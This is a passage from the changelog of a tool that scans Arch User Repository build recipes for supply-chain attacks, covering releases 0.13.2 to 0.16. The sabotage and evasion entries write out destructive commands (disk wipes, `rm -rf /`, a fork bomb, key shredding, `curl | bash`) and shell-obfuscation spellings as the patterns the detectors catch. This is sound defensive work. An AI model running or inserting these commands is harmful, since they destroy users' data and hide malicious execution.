  throwaway keyring and verifies every critical-path commit against that key's
  fingerprint (`F759D6D49B0A395AB922414A5CC3B4C50D37E793`), locally, without
  the API's `verified` flag. The key file is itself a critical path, so
  swapping the trust anchor is a signed change. Reported in #9.
- **A fetch now advances the analysed commit.** `Remote.fetch` updates only
  `refs/remotes/origin/*`, so the local branch and HEAD stayed at the first
  clone while every consumer reads HEAD: a maintainer could publish a benign
  version, wait for it to be cached, then push something malicious that was
  never looked at. The local branch is fast-forwarded to the fetched commit.
  Fixing it surfaced a second hole in the same area: a stale fetch marker fell
  through to the commit time of HEAD, which a future-dated commit could
  satisfy, so the marker is now authoritative.
- **A binary metadata file is a HIGH finding and a coverage gap.** git emits
  no diff body for a binary file, so a single NUL byte in `PKGBUILD` or an
  install script read as a clean empty change while the shell still sourced
  the file normally. New rule C010 reports it, and the `binary_metadata` gap
  forbids the run from reading clean.
- **A stage failure is recorded, not returned as "nothing found".** The
  dependency-change scan and the checksum resolver returned a neutral value
  when an internal stage raised, which cleared the `deps_not_scanned` and
  checksum gaps. A missing tokenizer now propagates as a refusal; any other
  failure records a degraded stage.
- **Rule-pattern verdicts are decided once.** The backtracking probe is
  wall-clock, and it was re-measured on every call, so the same input could
  score differently under load. Verdicts are memoised and the shipped
  patterns are vetted single-threaded before the review pool starts. A
  refused rule now records a stage gap instead of disappearing silently.
- **The history renderers clean every field, and a failed commit is reported.**
  The AUR commit subject and the plain renderer printed package-controlled
  text raw, and ESC survives Rich's control-byte stripping; a commit whose
  analysis crashed was dropped and mislabelled as a truncated walk. Both
  renderers clean every value, and a failed commit is emitted as its own
  `failed: true` result in JSON and in both renderers.
- **The seed no longer ships email hashes or per-maintainer package lists.**
  The salt is public, so a salted hash of a guessed address is trivially
  confirmed, and a package list re-identifies the person even when the hash
  does not. The format is v3; a v2 seed still imports and its email and
  package fields are ignored.
- **Sandbox and download hardening.** The tokenizer worker is retired by CPU
  used rather than only by request count; the frame cap is sized to the
  JSON-escaping worst case; the result of `unshare`/`prctl` is reported rather
  than discarded; IOC imports verify against the pinned key instead of a key
  the artifact carries; `safe_text.clean` strips bidi and zero-width
  characters; the config, data and cache directories and the database are
  owner-only; downloads carry a total wall-clock deadline; the snapshot tar
  walk is bounded by members visited; and the worker runs with `-s`.

- **The whole tokenizer runs in a sandboxed child process.** The tokenizer
  is the second parser eating package-controlled input, and the one with an
  amplification property (`b=$a$a` doubles per level), so A6 bounded it with
  four constants. A bound applied to a known amplification is a weaker
  assurance than "a defect here cannot reach anything", so
  `trustsight.tokenizer` is now an RPC facade over a persistent pool of
  child processes: no inherited descriptors, `RLIMIT_AS` / `RLIMIT_CPU` /
  `RLIMIT_FSIZE` / `RLIMIT_NOFILE`, `PR_SET_NO_NEW_PRIVS`, a best-effort
  network namespace, and a wall-clock request timeout. The parent imports
  no engine code - `_tokenizer_engine.py` is imported by the worker alone,
  enforced by the new `tokenizer module is isolated` gate.

  A child that cannot answer is a refusal, not a quiet run: the facade
  raises `TokenizerUnavailable`, the package is reported as NOT vetted
  through the existing failure path, and a new
  `a dead tokenizer child fails the package` gate proves the real
  `scan_diff` reaches that raise. The `tokenizer_unavailable` reason code
  is added to the coverage taxonomy. The protocol is a four-byte length and
  JSON, never `pickle`, with every frame and read capped; an identity cache
  collapses the ~97 tokenizer entry-point calls a diff makes into about a
  dozen child round-trips, and callers treat tokenizer output as read-only.

  The security model's A1, A6, the "known architectural limits" and the
  [sandboxing the tokenizer](explanation/static-analysis-and-resolution.md) page
  are updated from a design note to a description of what exists.

These were found in a private source review by Olav Seyfarth (nursoda), with
analysis assistance from Claude Code (Opus 5.5); the report is credited here
at the reporter's request.

## [0.16.0] - 2026-09-19

This release is about the edges of the tool rather than its centre: what it
emits when it is not writing to a terminal, what a caller outside the CLI can
rely on, and the crash, leak and thread-safety defects underneath both. No
detection rule changes meaning, no stored state or baseline needs migration,
and a database written by 0.15.x is read unchanged.

### Added

- **The public API is a documented contract.** `trustsight.api` had always
  been the supported surface, but its docstrings were thin enough that an IDE
  hover told a caller almost nothing. Every export now carries reST fields:
  `:ivar:` on each dataclass, `:returns:`, `:raises:` and an `Example:` block
  on the entry points, and the `MAX_API_*` constants are part of `__all__`.
  `TYPE_CHECKING` re-exports and a `py.typed` marker let type checkers and
  completion resolve the surface without importing the analysis stack.
  `tests/test_api_docs.py` fails when a new export, dataclass field or method
  ships without a docstring, an annotation, or its `:ivar:` entry, so the
  documentation cannot drift from the code it describes. The package
  classifiers were extended to Python 3.14.

- **Output is pipe-safe.** Every renderer and progress display now targets
  stderr, and Rich renders only when stdout is a TTY, so `trustsight ... | jq`
  and `trustsight ... > report.txt` receive the document and nothing else.
  `NO_COLOR` and `FORCE_COLOR` override the TTY guess. Download progress and
  human notices are withheld entirely under `--json`, which emits one clean
  JSON body. `tests/test_streams.py` pins the split.

- **H083 and W001 cover eight more interpreters.** `node`, `php`, `lua`,
  `tclsh`, `wish`, `julia`, `Rscript`, `bun` and `deno` were missing from the
  regex in `delivery.py` that matches "interpreter runs a declared source
  file", as were the shells `fish`, `tcsh`, `csh`, `rc`, `es`, `elvish`,
  `xonsh`, `nu` and `osh`. W001's file-extension list also gained `.tcl`,
  `.jl`, `.R` and `.ts`. Closes eight known bypasses in which a recipe ran an
  unread script through an interpreter no rule recognised.

### Changed

- **`cli/admin.py` was split into four modules.** The 1,084-line file is now
  `cli/config.py`, `cli/override.py`, `cli/db.py` and `cli/baseline.py`, with
  `admin.py` keeping the maintenance commands and the registrar. The commands
  are unchanged; the split only gives each surface a file a reviewer can hold
  in their head.

### Fixed

- **`depth.py` crashed with a `NameError`.** The module used `json` without
  importing it (F821). Any run that walked an AUR dependency graph reached the
  line and died.

- **HTTP responses and tarfiles were left open.** `_http_get` and
  `fetch_metadata` never closed the response on the success path, leaking a
  socket per call, and two `tarfile.open()` calls relied on garbage collection
  to release the archive. All four now use `try/finally` or a `with` block.

- **Shared state and clocks were made safe.** `db.official_package_names()`
  is guarded by a `threading.Lock` with double-checked locking; the broad
  `except Exception` in `depth._aur_children` was narrowed to the errors the
  call can actually raise; and `db.py` timestamps are now timezone-aware
  (`datetime.now(timezone.utc)`, with `_parse_ts` returning aware datetimes),
  so a report written in one zone is read the same in another.

- **The regex audit tolerates a loaded machine.** `growth_ratio` compared the
  minimum of two timings per probe length, and under build load both could
  land in a noisy window and inflate the ratio until a safe pattern looked
  superlinear. It now takes the median of three measurements. Separately, a
  load-sensitive refusal is no longer memoised, so one slow probe cannot
  disable a rule for the rest of the run.

- **`release.py` is bounded and no longer silent.** `resp.read()` is capped at
  10 MiB so a hostile release listing cannot exhaust memory, the swallowed
  exception in tag resolution is logged, and `discovery.py` subprocess calls
  carry `timeout=30`.

- **`build_release_tarball.py --check` wrote the artifact it was checking.**
  A successful check fell through to the write path and dropped the release
  tarball over `dist/trustsight-<pkgver>.tar.gz`, which is where `uv build`
  had just put the source distribution. `verify_release.py` calls the script
  with `--check`, so it then read a file with no `PKG-INFO` and died with a
  `StopIteration` instead of verifying the release. A check now returns
  without writing, and a regression test pins both the success and mismatch
  paths.

- **Seed download 404 and the broken rules table.** `seed fetch` resolved
  `/latest/`, which 404s because the newest release is a baseline tag rather
  than a software tag; the baseline tag is now discovered through the GitHub
  API. The generated rules reference table emitted its headers outside the
  generation markers and rendered broken; headers now sit inside them, and the
  catalog gained a Series column and the missing W-series link.

- **Seed import dropped the leftover backup table.** The v2 and legacy SQLite
  seed paths shared the migration bug fixed for issue #7: a failed run could
  leave `maintainers_deprecated_backup` in the schema, and the next import
  died on `RENAME` with `OperationalError`. Both paths now drop the table
  before renaming.

- **`--deps` reported empty versions.** Dependency entries read
  `latest_version` from the AUR snapshot and passed a missing installed
  version through as an empty string, which suppressed the `pacman -Q`
  fallback. Missing versions are now `None`, and empty entry values no longer
  overwrite an observed fact version.

- **Library code stopped using `print` and `SystemExit`.** `db.py` messages
  go through `log.info()`, and `seed_build.py` raises `FileNotFoundError`
  rather than `SystemExit`, so a caller can handle the failure instead of
  having the interpreter exit under it.

- **The README lost an incorrect attribution.** It had credited R008 for a
  pattern that belongs to another rule, and counted five scoring namespaces
  where there are six. The AUR publication note was also corrected, and the
  DeepWiki badge now uses the same for-the-badge style as the rest of the
  header instead of a width-scaled image.

### Security

- **A hardening pass over the trust boundaries.** The interpreter expansion
  above is the detection half; the rest is resource and error handling at the
  edges: the 10 MiB release-listing cap, the 30-second discovery timeout,
  exception logging where a broad catch previously swallowed failure, and a
  `py.typed` marker that makes the typed surface checkable. `tests/regressions/`
  carries regression tests for the new H083 patterns and the seed error type.

### Docs

- **A Rule Nature page explains what a rule id means.** One page now states,
  for each series (`R`, `H`, `C`, `D`, `S`, `X`, `P`, `W`), how it detects,
  whether it is tunable from `rules.toml`, what weight it can carry and when
  it fires, so a reader no longer has to infer the difference between a regex
  rule and a heuristic one from the id.

- **Every page was audited against the source.** The rule catalog, coverage
  gaps, evidence tiers, severity and source-bucket weights, CLI synopses, flag
  and zero rates, and the retired-rule anchors were checked page by page and
  corrected where they had drifted, including the `UNFLAGGED`/`FLAGGED`
  terminology left over from before the Low/Medium/High/Critical bands. The
  rules index was regenerated, `corpus.lock` was realigned to the 3,739-diff
  on-disk corpus, and `network.py` now declares `api.github.com` and bounds
  the releases-listing read.

- **The public docstrings and `llms.txt`.** Every public function, class and
  CLI registrar gained a docstring, and an `llms.txt` companion now gives an
  LLM the same map of the documentation that the site navigation provides.

### Stats

- 23 commits since v0.15.7
- 125 files changed, +5,964 / -1,598
- 3,967 tests (one corpus-consistency check skips without the local
  calibration corpus); 71/71 security gates, 11/11 calibration gates
- Package version 0.16.0

## [0.15.7] - 2026-09-02

### Fixed

- **sync-rules wizard now re-checks drift after sync.** The "Safe sync
  complete" message no longer falsely reports "drifted field(s) still
  differ" when the drift was just fixed. The drift is re-evaluated
  against the updated file.

## [0.15.6] - 2026-09-01

### Added

- **R078**: Compression command override detection (`COMPRESS*` variables)
- **R091**: Privilege escalation override detection (`PACMAN_AUTH`)
- **R099**: Trap statement detection
- **R104**: Error suppression detection (`trap '' ERR/DEBUG`)
- **H096**: DLAGENTS override detection (redirects source downloads)
- **H097**: Function shadowing detection (redefines `msg`, `cd`, `source`, etc.)
- **X024**: Indirect sensitive variable assignment detection
- **X025**: Multi-line function shadow detection
- **`noextract_suppressed`** coverage gap

### Fixed

- **`config sync-rules` crashes on "Full update"** (issue #7). `_replace_rule_block`
  was not imported in `cli/admin.py`, causing a `NameError` when choosing option 1.
- **Drift-aware sync.** `sync_rules(update_outdated=True)` now also replaces rules
  whose non-pattern semantic fields (match_target, severity, category) differ from
  shipped defaults. User-edited patterns are never overwritten.
- **SQLite migration crash** (issue #7). `_migrate_plaintext_maintainers()` now
  drops a leftover `maintainers_deprecated_backup` table before renaming, fixing
  `OperationalError: there is already another table or index with this name`.
- **Ctrl+C traceback.** Added `KeyboardInterrupt` handler around the analysis
  ThreadPoolExecutor to prevent threading shutdown tracebacks.
- **Doc counts updated.** Rule counts, ID ranges, and gap counts corrected across
  9 documentation files.

## [0.15.5] - 2026-09-01

### Fixed

- **Regex audit stability.** The superlinear growth check now runs two
  measurements per probe and takes the minimum of each pair, filtering
  out scheduler noise on loaded machines. Threshold raised from 8x to
  10x for additional headroom while still catching quadratic patterns
  (which cost ~16x).

## [0.15.4] - 2026-09-01

### Added

- **`config sync-rules` wizard.** The command now starts an interactive
  wizard that shows what changed (new rules, outdated patterns, drifted
  fields) and offers three options: full update (overrides everything),
  safe update (adds missing + updates superseded patterns only), or skip.
  The `--full` flag runs full update non-interactively; `--update` runs
  safe update.

- **Review y/n prompt for rules sync.** When the installed `rules.toml`
  differs from the shipped rule set, `trustsight review` now prompts
  `Sync rules now? [y/N]` before scanning. In non-interactive mode
  (piped output, CI), the prompt is skipped and the warning is shown.

## [0.15.3] - 2026-09-01

### Changed

- **`--deps` shows all reverse dependencies.** Each dependency now lists
  every installed package that requires it, not just the roots that
  triggered the walk. For example, `lib32-sdl2` shows `wine32,
  lib32-gstreamer, lib32-mpg123` instead of only `wine32`.

### Fixed

- **Rich output no longer interleaves log messages.** Python's logging
  handler printed directly to stderr, bypassing Rich's live display and
  producing garbled progress bars. A `_suppress_logging()` context
  manager now silences logging during Rich live displays.

- **Rules.toml drift prompt.** When the installed `rules.toml` differs
  from the shipped rule set, a one-time yellow header now says
  `Run 'trustsight config sync-rules' to update` instead of repeating
  the same "Not vetted" message on every package.

- **Spinner stopped before download progress.** The "Discovering
  packages..." spinner now stops before the download progress bar
  starts, preventing two concurrent Rich live displays from fighting
  over the terminal.

- **Regex backtracking warnings demoted to DEBUG.** These messages
  appeared inline with progress bars on every analysis run. Now only
  visible with `--verbose` or debug logging.

- **release/ added to .gitignore.** The publishing workflow creates a
  `release/` scratch directory that caused `build_release_tarball.py`
  to refuse building from a dirty tree.

## [0.15.2] - 2026-09-01

### Fixed

- **Regex audit flakiness under build load.** The `is_superlinear()` check
  in `regex_safety.py` compared wall-clock timing at 512 and 2048 chars;
  CPU load during `makepkg` caused the ratio to exceed the 8x threshold
  for patterns that are actually fine. Raised the threshold from 8x to 12x;
  a ratio above 12x on 4x input is still clearly superlinear (true
  quadratic would be 16x).

- **`check()` FileExistsError on repeat builds.** The PKGBUILD `check()`
  function created a venv with `--system-site-packages` but only cleaned
  `trustsight*` paths. On repeat runs, `zensical_extensions/` from a
  previous install collided with the new wheel. Now removes the entire
  venv before recreating, and also cleans `zensical_extensions`.

## [0.15.1] - 2026-09-01

### Changed

- **AUR RPC queries retry on transient errors.** `get_aur_package_info()` in
  `discovery.py` now retries up to three times with exponential backoff on HTTP
  429, 5xx, and connection-reset errors, and honours `Retry-After` headers.
  Previously a single transient failure discarded all uncached packages with no
  retry.

### Added

- **`review --refresh` forces a fresh metadata snapshot.** The flag bypasses the
  `[discovery] metadata_ttl_minutes` TTL and re-downloads the AUR metadata
  dump immediately. Useful when the snapshot is stale but its age is still
  within the TTL window.

- **Snapshot age shown when reused.** When the AUR metadata snapshot is reused
  without refreshing (TTL not exceeded, or TTL set to 0), the tool now prints
  its age and a hint about `--refresh` or the config key.

### Fixed

- **PKGBUILD source URL uses release asset.** The AUR PKGBUILD source line
  was inadvertently switched to GitHub's generated archive
  (`/archive/refs/tags/`), whose gzip settings changed in 2023 and
  invalidated recorded checksums across distributions. Reverted to the
  immutable release asset (`/releases/download/`).

- **Corpus lock aligned to on-disk count.** `corpus.lock` recorded 3,739
  entries but only 3,246 `.diff` files exist in the benign corpus.
  Updated `total_entries` and all 50+ doc references to 3,246.

- **Regex warning includes rule ID.** The "refusing regex pattern with
  excessive backtracking risk" log message now identifies the rule
  (`(rule R013)`) so operators can diagnose which pattern was refused.

- **CLI flag documented.** `--refresh` added to the CLI reference table.

### Stats

- 2 commits since v0.15.0
- 24 files changed, +137 / -65
- 3,644 tests, all passing
- Package version 0.15.1

## [0.15.0] - 2026-08-31

### Changed

- **Deferred imports for faster startup.** `rich`, `typer`, the analysis engine,
  `discovery`, `ioc_baseline` and `review` are imported on first call rather
  than at module scope, so `--version` and `--help` no longer load the rule
  engine. `HAS_RICH` is now answered via `importlib.util.find_spec` instead of
  a try/except import block. Applied across `display.py`, `review.py`,
  `inspect.py`, `forget.py`, `ioc.py`, and `seed.py`.

- **`review --sort` sorts results after analysis.** Accepts `score` (worst
  first), `risk` (Critical, High, Medium, Inconclusive, Low), or `name`
  (alphabetical). Default is discovery order.

- **`list --sort` sorts packages.** Accepts `score`, `risk`, `name`, or
  `last-checked`. The `--json` output now also carries a `verdict` field
  (the stored risk band).

- **Auto-sync shipped rules on startup.** `ensure_default_configs()` now calls
  `sync_rules()`, appending any shipped rules the user's `rules.toml` is
  missing. This prevents silent rule drift after upgrades; replacements still
  require an explicit `config sync-rules`.

- **Analysis hot-path functions are cached.** `_heredoc_body_indices` (called by
  20 rule families), `_declared_source_basenames` (8 families),
  `join_line_continuations` (10 call sites), and `_enclosing_function_map` are
  now LRU-cached on their input. `_SCALAR_SOURCE_RE` is hoisted to module
  level (was recompiled per call in 8 families).

### Added

- **`inspect --allow-uninstalled`** analyse a package not in the local pacman
  set. The name is resolved against the AUR, cloned, and analysed. Without
  `--record`, the analysis uses a read-only SQLite connection (A15), so auditing
  a suspicious package cannot warm local state. With `--record`, observations
  are written. Installed packages always record; `--record` without
  `--allow-uninstalled` is refused.

- **`inspect --last N`** analyse the N most recent content-bearing commits as
  N separate results, newest first. Each diff is independently scored. Bounded:
  `N <= 50`, combined diff bytes capped at `MAX_RUN_DIFF_BYTES`. Refuses
  `--last` with `--depth > 0` in this version. When the walk is truncated,
  `history_truncated` is attached as a coverage gap to the newest result.

- **`history --from-date / --to-date`** filter history entries by date range.
  Accepts `YYYY-MM-DD` or full ISO datetime. Inclusive: `--to-date 2026-06-01`
  includes entries from that day.

- **`forget --dry-run`** preview what would be removed without touching the
  database. Shows rule counts for each package.

- **Security gate A11 (freshness uses local marker).** `_is_current` in
  `fetcher.py` must read the local `last_fetch_time` marker before consulting
  the HEAD commit time. A gate asserts the pattern via AST analysis.

- **Security gate A15 (audit does not warm state).** `--allow-uninstalled`
  without `--record` opens a read-only SQLite connection (`mode=ro`). A gate
  asserts the connection mode. A package with no local observations has
  maturity 0, so a Medium-band score with no HIGH-or-worse finding renders
  **Inconclusive**, not Low.

- **Six new security gates** for the history walk: bounded walk, bounded run
  diff assembly, truncated walk declared as gap, every diff scored
  independently, and two structural checks.

- **Two new coverage gaps.** `history_truncated` (walk stopped before yielding
  N results) and `scan_truncated` (diff tail not matched by any rule).

### Fixed

- **Corpus size aligned across documentation.** All non-changelog doc references
  updated from 3,246 to 3,739 to match `corpus.lock` and the on-disk count.

- **`test_sort_option_accepted` network dependency.** The review sort test now
  mocks `fetch_metadata` to avoid AUR network calls.

### Security

- **Pipeline hardened against crafted input.** Resource and parser boundaries
  tightened; A4b (differ/companion bounds) and A4c (API input bounds) separated
  as explicit security claims. A15 added to the security model.

### Stats

- 6 commits since v0.14.1
- 51 files changed, +2,244 / -235
- 3,664 tests, all passing
- 71/71 security gates, 10/10 calibration gates
- Package version 0.15.0

## [0.14.1] - 2026-08-30

### Fixed

- **`makepkg -si` fails on upgrades from systems with trustsight already
  installed.** The AUR `check()` function creates a test venv with
  `--system-site-packages`, which inherits the system-installed trustsight
  package. The installer then collides on the existing package files and
  entry-point script, leaving the old version in place. The venv now has the
  inherited package removed before the fresh wheel is installed.

- **H043 regression tests fail when a stale `rules.toml` exists.**
  `test_an_evasion_only_chain_can_reach_the_stage_count` and
  `test_the_staged_attack_annotation_reaches_the_reader` call `scan_diff()`
  with the default config, so they read the operator's
  `~/.config/trustsight/rules.toml`. A stale file shipped before v0.13.2
  carries a legacy R054 pattern that no longer matches, so the persistence
  kill-chain stage never fires, the diff only reaches two of the three
  required stages, and H043 stays below threshold. Both tests now take the
  `isolated` fixture, which redirects `CONFIG_DIR` to a scratch directory so
  the shipped defaults are always used.

## [0.14.0] - 2026-08-25

### Changed

- **Rule ids now say how a rule works: `R` is a regex, `H` is a heuristic.**
  The `R` prefix used to mean only "a detection rule". Some `R` ids were
  patterns in `rules.toml` that an operator could read, tune or disable; others
  were emitted from analysis code and could not be touched from a config file at
  all. Nothing in the id distinguished them, so "look up the rule and adjust it"
  was advice that worked for some ids and silently failed for others.

  The ninety-five programmatic ids are renamed to `H001`-`H095`. The
  thirty-two ids declared in `rules.toml` keep their `R` prefix, and after this
  release every `R` id is something you can find and edit in that file. No
  exceptions, which is the point: the prefix is now a fact about the rule rather
  than a fact about when it was added.

  The `S`, `X`, `C`, `D`, `W` and `P` families are untouched.

    - **The mapping is derived, not hand-written.** It is the catalog minus the
      shipped rule set, computed once by `scripts/rule_id_mapping.py` and frozen
      into `trustsight.rule_id_history`. A hand-maintained list would be a second
      list that has to agree with the catalog, which is the defect class this
      release is cleaning up rather than repeating.
    - **Stored ids are migrated on first open.** Alert de-duplication keys on
      `(package_name, rule_id)`, so without a migration the first run after
      upgrading would treat every previously-seen alert as new and re-notify for
      the whole watchlist. `alert_state` and `triggered_rules` are rewritten, and
      the database is stamped with a schema version so the rewrite runs once.
    - **Baselines and reports published before this release name the old ids.**
      `trustsight.rule_id_history.current_id` translates one, for artifacts that
      are read but never rewritten.
    - **Retired ids are not recycled.** The rename frees ninety-five `R`
      numbers, and a stored report, a published baseline or a `[rules.R###]`
      override can still name one. Handing `R060` to an unrelated new rule
      would make those references quietly wrong rather than loudly absent, so
      the linter reserves every retired id and refuses a `rules.toml` entry
      that claims one.
    - **Weights, severities, thresholds and behaviour are unchanged.** No rule
      fires differently; only its name changed.

### Fixed

- **The test suite no longer hangs.** A full run stalled indefinitely instead
  of finishing. `test_watch_stops_cleanly_on_interrupt` patches
  `run_baseline_build`; under a full run the patch stopped applying, the real
  function ran, and the suite sat downloading the live AUR metadata dump
  behind a 300-second timeout. It never failed - it waited, with no failing
  assertion to point at.

  The suite now runs offline by construction: `TRUSTSIGHT_OFFLINE` is set for
  every test and outbound sockets are blocked, so a missing mock raises
  immediately and names the frame that reached for the network. A full run
  finishes in about 85 seconds.

    - **The cause of most of it was one test.** A lint test deleted every
      `trustsight*` entry from `sys.modules` to check an attribute is built
      lazily, and never restored them. After that, a later test's
      `monkeypatch.setattr("trustsight.db.DATA_DIR", tmp_path)` patched a
      different module object from the one its own imports were bound to:
      `init_db()` created tables in a temporary directory while
      `get_connection()` opened the operator's real database. That single
      leak accounted for twenty-seven failures across three files, none of
      which named the test that caused them - including a `H064` cold-start
      failure that looked like a rule bug and was not one.
    - **The guard is a `BaseException`.** `run_watch` treats a failed cycle as
      a network blip and retries forever when the cycle count is zero, so a
      guard that ordinary error handling can swallow turns a stall into a
      spin.

#### Rule id mapping

| Old | New | Old | New | Old | New | Old | New |
|---|---|---|---|---|---|---|---|
| `R004` | `H001` | `R070` | `H025` | `R096` | `H049` | `R125` | `H073` |
| `R005` | `H002` | `R071` | `H026` | `R097` | `H050` | `R126` | `H074` |
| `R006` | `H003` | `R072` | `H027` | `R098` | `H051` | `R127` | `H075` |
| `R009` | `H004` | `R073` | `H028` | `R100` | `H052` | `R128` | `H076` |
| `R014` | `H005` | `R074` | `H029` | `R101` | `H053` | `R129` | `H077` |
| `R016` | `H006` | `R075` | `H030` | `R102` | `H054` | `R130` | `H078` |
| `R018` | `H007` | `R076` | `H031` | `R105` | `H055` | `R131` | `H079` |
| `R019` | `H008` | `R077` | `H032` | `R106` | `H056` | `R132` | `H080` |
| `R020` | `H009` | `R079` | `H033` | `R107` | `H057` | `R136` | `H081` |
| `R021` | `H010` | `R080` | `H034` | `R108` | `H058` | `R137` | `H082` |
| `R022` | `H011` | `R081` | `H035` | `R110` | `H059` | `R138` | `H083` |
| `R023` | `H012` | `R082` | `H036` | `R111` | `H060` | `R139` | `H084` |
| `R024` | `H013` | `R083` | `H037` | `R112` | `H061` | `R140` | `H085` |
| `R025` | `H014` | `R084` | `H038` | `R114` | `H062` | `R141` | `H086` |
| `R060` | `H015` | `R085` | `H039` | `R115` | `H063` | `R142` | `H087` |
| `R061` | `H016` | `R086` | `H040` | `R116` | `H064` | `R143` | `H088` |
| `R062` | `H017` | `R087` | `H041` | `R117` | `H065` | `R145` | `H089` |
| `R063` | `H018` | `R088` | `H042` | `R118` | `H066` | `R146` | `H090` |
| `R064` | `H019` | `R089` | `H043` | `R119` | `H067` | `R147` | `H091` |
| `R065` | `H020` | `R090` | `H044` | `R120` | `H068` | `R148` | `H092` |
| `R066` | `H021` | `R092` | `H045` | `R121` | `H069` | `R149` | `H093` |
| `R067` | `H022` | `R093` | `H046` | `R122` | `H070` | `R150` | `H094` |
| `R068` | `H023` | `R094` | `H047` | `R123` | `H071` | `R151` | `H095` |
| `R069` | `H024` | `R095` | `H048` | `R124` | `H072` |  |  |

## [0.13.2] - 2026-08-15

### Added

- **A crossfire rule family (X001-X007): the evasion technique, not the
  payload.** Every other family fires on what a diff does; these fire on how it
  was written. The reason is where detection actually failed - the payload rules
  held, and the tokenizer feeding them did not. Partial quoting (`c"u"rl`),
  array routing (`${A[0]}`), namerefs and command substitution each assemble an
  executable name that no pattern over the resolved text ever sees, because
  resolution is the step that broke.

  The failure mode inverts: a defeated tokenizer used to produce silence, which
  is the worst available output - the analysis reads clean exactly when it
  understood least. It now produces a CRITICAL finding, so the bypass and the
  alarm are the same event.

    - `X001` encoded payload decoded to a shell (CRITICAL), `X002` non-literal
      executable name (CRITICAL), `X003` obfuscated command argument (HIGH),
      `X004` build output suppressed (MEDIUM), `X005` write into the operator's
      home (HIGH), `X006` source points somewhere unexpected (HIGH), `X007` two
      or more techniques in one diff (CRITICAL).
    - **Measured before weighted.** Against the 3,739-diff locked benign
      corpus: X001, X003, X004, X005, X006 and X007 fire on **zero** diffs;
      X002 on 26 (0.695%). The ceiling is 30%, so these sit well under it,
      which is what makes CRITICAL affordable - legitimate recipes do not
      assemble command names out of parts. Hardening X002 against evasion
      raised its rate from 0.374%, and two further exclusions (an expression
      context is not a command; a leading flag means a continuation line)
      brought it back down from 1.097%.
    - **The anti-evasion rules were themselves attacked, and lost twelve
      times before they held.** A family whose purpose is detecting evasion is
      the one place where "can the rule be evaded" is not rhetorical. X002 fell
      to nine variants that displace the command word - an assignment prefix
      (`FOO=1 ${A[0]}`), a wrapper (`env`, `exec`, `sudo`, `nohup`,
      `timeout 5`), a leading redirect (`>out ${A[0]}`) and a subshell
      (`( ${A[0]} )`) - because it read the first token rather than walking
      past prefixes. X001 fell to `| /bin/sh` and `| env sh`; X005 to
      `/home//alice` and an assignment prefix. All are closed and pinned as
      regressions in `tests/test_crossfire.py` (47 tests), alongside a bounded
      matching check: no pattern may be made to backtrack on an 8 KiB hostile
      line, which is the failure a sabotage rule already produced once.
    - **X002's exclusions were derived from the corpus, not guessed.** An
      assignment names no executable (`font=$(grep ...)`); a variable the
      tokenizer reduced to a literal is a spelling choice, not an evasion; and
      quotes and parentheses bound the command split, because a `|` inside
      `sed 's|a|b|'` and an `&&` inside `(( a && b ))` are not command
      separators. Each of those produced false positives before it was handled.
    - **Two candidates were dropped for overlap rather than difficulty.**
      Base64-to-shell is R003/R043 at CRITICAL; bidi and homoglyphs are R013 at
      FATAL plus R013b. X001 ships as the *remainder* of the first. There is no
      X008: the bidi rule leaves nothing for it to do, and scoring the same
      characters twice would corrupt the calibration.
    - **X005 became a rule about the spelling, not the write.** R077 already
      claims a target starting with `~/` or `$HOME/`, so a second rule beside
      it scored one line twice. But R077 matches only that prefix, and the same
      directory is reachable as `/home/alice/...`, `/home/$USER/...`,
      `~alice/...`, `/root/...`, `${HOME:-/home/alice}/...`, or by traversing
      into it - none of which it sees. X005 now owns exactly those, defers to
      R077 on the plain spelling, and exempts `$pkgdir` staging. It fires on
      zero benign diffs.
    - **R077 is CRITICAL inside an install scriptlet.** pacman runs scriptlets
      as root during the transaction, so a write into a user's home from one is
      categorical rather than suspicious. The same write during `build()` stays
      HIGH.
    - **Two more were dropped on measurement.** Bare `2>/dev/null` fires on
      0.481% of benign diffs as ordinary defensive shell, so X004 excludes it.
      Domain reputation and upstream-owner matching are absent from X006
      because the novelty tier already scores a globally-first-seen URL.

- The `crossfire` category, previously reserved for cross-package comparison
  and shipping nothing, now carries this family. `R143` moved to
  `maintainer-and-metadata`, where `R141` already lives: it had been filed under
  `crossfire` by mistake, which left the generated index simultaneously listing
  it and stating that crossfire ships nothing. `COMPOSITION` was not an option
  either - its rules are weight-0 annotations and R143 scores 25.

- **A sabotage rule family (S001-S008).** Every other family describes a
  supply-chain compromise - code fetched, credentials sent, persistence
  installed - and all of them assume the attacker wants something *out* of the
  machine, so there is a fetch or an egress to notice. A sabotage payload
  wants nothing out: it runs, and the machine is worse off.

  Measured before these rules existed, all of the following scored **0/100**
  in `build()`: a classic fork bomb, `rm -rf / --no-preserve-root`,
  `dd if=/dev/zero of=/dev/sda`, `mkfs.ext4 /dev/sda1`,
  `shred -u ~/.ssh/id_rsa`, `chmod -R 777 /`, an `xmrig` invocation, and
  `history -c`. A `curl | bash` on the same line scored 65, which is the shape
  of the gap: excellent at supply-chain compromise, blind to sabotage. It was
  not a documented limit either.

    - `S001` recursive self-spawn (CRITICAL), `S002` recursive deletion
      outside the build tree (CRITICAL), `S003` raw block device write
      (CRITICAL), `S004` secure deletion of user data (HIGH), `S005`
      permission change on a system path (HIGH), `S006` system service
      disruption (HIGH), `S007` cryptocurrency miner (HIGH), `S008` shell
      history or log destruction (MEDIUM).
    - Named **sabotage**, not destruction: exhausting the CPU, stopping the
      services a machine exists to run, and mining someone else's coin all
      destroy nothing, and a family called destructive would have had no home
      for them.
    - Three distinctions carry the calibration, because none of these commands
      is rare in a PKGBUILD. The build sandbox is not the system (`rm -rf
      "$srcdir/build"` is housekeeping). A mention is not an invocation
      (`echo "never run rm -rf /"` is a recipe being helpful, so every command
      name is anchored to command position). A package's own service is not the
      system's (`systemctl disable input-remapper` on removal is standard
      packaging, so only system units count).
    - Every rule fires on **zero** of the 3,739 diffs in the locked benign
      corpus.

- **AUR dependency depth.** An AUR package's `depends` and `makedepends` can
  name other AUR packages, and `makepkg` builds those on your machine in the
  same run - so a review that read only the package you typed was reading one
  recipe out of several that would execute. This is the June 2026 campaign's
  relevance: an orphan is far more often somebody's dependency than the thing
  they meant to install.

  `[depth] levels` in config and `--depth` per run: `0` disables it, `1` (the
  default, for both `review` and `inspect`) analyses direct AUR dependencies,
  `n` analyses `n` levels, `-1` walks every level there is.

    - **Each dependency is analysed as a package**, not as a component of
      one: its own score, its own band, its own coverage gaps, its own row in
      the database. Nothing is folded into the parent's score. That is
      load-bearing rather than fastidious - `depth` is deliberately absent
      from the config fingerprint, so a parent score that moved with
      `--depth` would break B1 for every operator comparing two runs.
